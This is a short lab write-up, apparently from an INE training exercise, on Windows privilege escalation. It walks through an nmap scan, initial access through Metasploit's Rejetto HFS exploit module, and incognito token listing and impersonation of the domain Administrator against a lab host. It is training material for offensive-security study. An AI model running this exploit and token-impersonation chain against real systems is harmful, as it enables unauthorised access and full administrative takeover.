# Privilege Escalation: Impersonate

## Lab Environment

In this lab environment, you will be provided with GUI access to a Kali machine. The target machine will be accessible at **demo.ine.local**.

**Objective:** Escalate the privilege on a Windows machine.

## Tools

* Nmap
* Metasploit Framework

## Writeup

```sh
nmap -sSVC demo.ine.local
```

<figure><img src="../../../../../.gitbook/assets/image (453).png" alt=""><figcaption></figcaption></figure>

```sh
msfconsole
use exploit/windows/http/rejetto_hfs_exec
set rhosts demo.ine.local
run
```

<figure><img src="../../../../../.gitbook/assets/image (454).png" alt=""><figcaption></figcaption></figure>

```sh
getprivs
```

<figure><img src="../../../../../.gitbook/assets/image (455).png" alt=""><figcaption></figcaption></figure>

```sh
load incognito
list_tokens -u  # List available tokens
```

<figure><img src="../../../../../.gitbook/assets/image (456).png" alt=""><figcaption></figcaption></figure>

```sh
impersonate_token "ATTACKDEFENSE\Administrator"
getuid
```

<figure><img src="../../../../../.gitbook/assets/image (457).png" alt=""><figcaption></figcaption></figure>
